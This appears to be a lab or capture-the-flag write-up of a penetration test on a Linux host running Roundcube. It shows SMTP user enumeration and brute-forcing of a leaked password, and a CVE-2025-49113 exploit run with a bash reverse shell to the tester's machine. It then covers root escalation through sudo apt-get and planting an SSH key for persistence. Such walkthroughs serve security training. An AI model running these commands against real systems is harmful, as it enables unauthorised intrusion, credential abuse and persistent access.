# Objective
You have been assigned a penetration test against a Linux server in the client's network. Your objective is to gain root access. The client has planted three flags on the system, retrieving each of these flags demonstrates impact.

Another team member pulled down a list of names and passwords from DeHashed... but are unsure if any of them are valid.

# Enumeration
## Open ports
```python
❯❯❯ nmap -p- --min-rate=1000 -sT -Pn 10.0.27.236 -vv

Nmap scan report for 10.0.27.236
Host is up, received user-set (0.093s latency).
Scanned at 2026-12-21 17:30:44 GMT for 64s
Not shown: 65532 closed tcp ports (conn-refused)
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack
25/tcp open  smtp    syn-ack
80/tcp open  http    syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 64.89 seconds
```

## Nmap
```python
❯❯❯ nmap -p 22,25,80 -A --min-rate=1000 -sT -Pn aftermath.hsm                                                                                                                    
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-21 17:33 +0000
Nmap scan report for aftermath.hsm (10.0.27.236)
Host is up (0.094s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 a4:f0:03:80:46:18:04:53:47:2e:bf:8d:c1:9e:66:26 (ECDSA)
|_  256 ed:38:36:53:81:bf:c3:15:a2:22:d8:cc:49:3c:63:3d (ED25519)
25/tcp open  smtp    Postfix smtpd
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=kali
| Subject Alternative Name: DNS:kali
| Not valid before: 2026-03-02T19:39:52
|_Not valid after:  2036-02-28T19:39:52
|_smtp-commands: kali, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN, SMTPUTF8, CHUNKING
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Home
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X
OS CPE: cpe:/o:linux:linux_kernel:4.15
OS details: Linux 4.15
Network Distance: 3 hops
Service Info: Host:  kali; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

# SSH (22)

```python
❯❯❯ ssh root@aftermath.hsm
The authenticity of host 'aftermath.hsm (10.0.27.236)' can't be established.
ED25519 key fingerprint is: SHA256:R/StPRfknLFY8lHlMGCWgjb34+DNGFIAvY54xfHUHrs
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'aftermath.hsm' (ED25519) to the list of known hosts.
root@aftermath.hsm's password: 
```

Password based auth

# HTTP (80)

![841](Pasted%20image%2020261221173907.png)

Landing page has no functionality, and nothing in the source code

## Feroxbuster

```python
❯❯❯ feroxbuster -u http://aftermath.hsm/ -C 404,403 --dont-filter

200      GET       59l      144w     1299c http://aftermath.hsm/
301      GET        9l       28w      318c http://aftermath.hsm/roundcube => http://aftermath.hsm/roundcube/
301      GET        9l       28w      330c http://aftermath.hsm/roundcube/public_html => http://aftermath.hsm/roundcube/public_html/
```

Looks like there is a roundcube install

## Getting roundcube version

```python
❯❯❯ curl -s http://aftermath.hsm/roundcube/ | grep rcversion
rcmail.set_env({"task":"login","standard_windows":false,"locale":"en_US","devel_mode":null,"rcversion":10509,"cookie_domain":"","cookie_path":"/","cookie_secure":false,"dark_mode_support":true,"skin":"elastic","blankpage":"skins/elastic/watermark.html","refresh_interval":60,"session_lifetime":600,"action":"","comm_path":"./?_task=login","compose_extwin":false,"date_format":"yy-mm-dd","date_format_localized":"YYYY-MM-DD","request_token":"lFZtFcwYsx89AlnBYDnJfQ5SCNSwa8LX"});
```

This curl command reveals the version info of the roundcube instance

```python
"rcversion":10509
```

And after researching this i get roundcube version `1.5.9`

# CVE-2025-49113

This roundcube version is vulnerable to a post auth RCE

So first ill have to authenticate

https://github.com/cytopia/smtp-user-enum

Ill use SMTP to enumerate users

```python
❯❯❯ smtp-user-enum -U names.txt aftermath.hsm 25

[----] flynn      550 5.1.1 <flynn>: Recipient address rejected: User unknown in local recipient table
[----] jason      550 5.1.1 <jason>: Recipient address rejected: User unknown in local recipient table
[----] maria      252 2.0.0 maria
```

I have found a user `maria`

Ill now attempt a brute force attack using the password list

After a while i get access with `maria:1qaz2wsx`

![](Pasted%20image%2020261221235927.png)

Now i can work on getting RCE

```python
❯❯❯ penelope -p 443 
[+] Listening for reverse shells on 0.0.0.0:443 -> 127.0.0.1 • 192.168.86.128 • 10.200.148.120
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
```

I first of all start a listener on my machine

https://github.com/hakaioffsec/CVE-2025-49113-exploit

```python
❯❯❯ php CVE-2025-49113.php http://aftermath.hsm/roundcube/ maria 1qaz2wsx "bash -c 'exec bash -i &>/dev/tcp/10.200.148.120/443 <&1'"
[+] Starting exploit (CVE-2025-49113)...
[*] Checking Roundcube version...
[*] Detected Roundcube version: 10509
[+] Target is vulnerable!
[+] Login successful!
[*] Exploiting...
```

Ill run a reverse shell

```python
❯❯❯ penelope -p 443 
[+] Listening for reverse shells on 0.0.0.0:443 -> 127.0.0.1 • 192.168.86.128 • 10.200.148.120
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => kali 10.0.27.236 Linux-x86_64 👤 www-data(33) 😍️ Session ID <1>
[+] Upgrading shell to PTY...
[+] PTY upgrade successful via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/kali/.penelope/sessions/kali~10.0.27.236-Linux-x86_64/2026_12_22-00_47_00-930.log
──────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@kali:/$ whoami
www-data
www-data@kali:/$ 
```

I now have a shell

```python
www-data@kali:/$ find / -type f -name 'user.txt' 2>/dev/null
/usr/user.txt
```

I can get the user flag

# Access as root

```python
www-data@kali:/$ sudo -l
Matching Defaults entries for www-data on kali:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User www-data may run the following commands on kali:
    (ALL) NOPASSWD: /usr/bin/apt-get
www-data@kali:/$ 
```

I have some sudo permissions

https://gtfobins.org/gtfobins/apt-get/#inherit

```python
www-data@kali:/$ sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh
# whoami 
root
# 
```

I am now root

Ill get my public key and put it in authorized keys of the root user

```python
❯❯❯ ssh root@aftermath.hsm -i /home/kali/.ssh/id_ed25519 
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-190-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Tue Dec 22 12:57:06 AM UTC 2026

  System load:  0.0                Processes:             131
  Usage of /:   39.6% of 11.21GB   Users logged in:       1
  Memory usage: 19%                IPv4 address for eth0: 10.0.27.236
  Swap usage:   0%


Expanded Security Maintenance for Applications is not enabled.

216 updates can be applied immediately.
153 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


The list of available updates is more than a week old.
To check for new updates run: sudo apt update


The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

root@kali:~# 
```

I can then log in to SSH using my private key







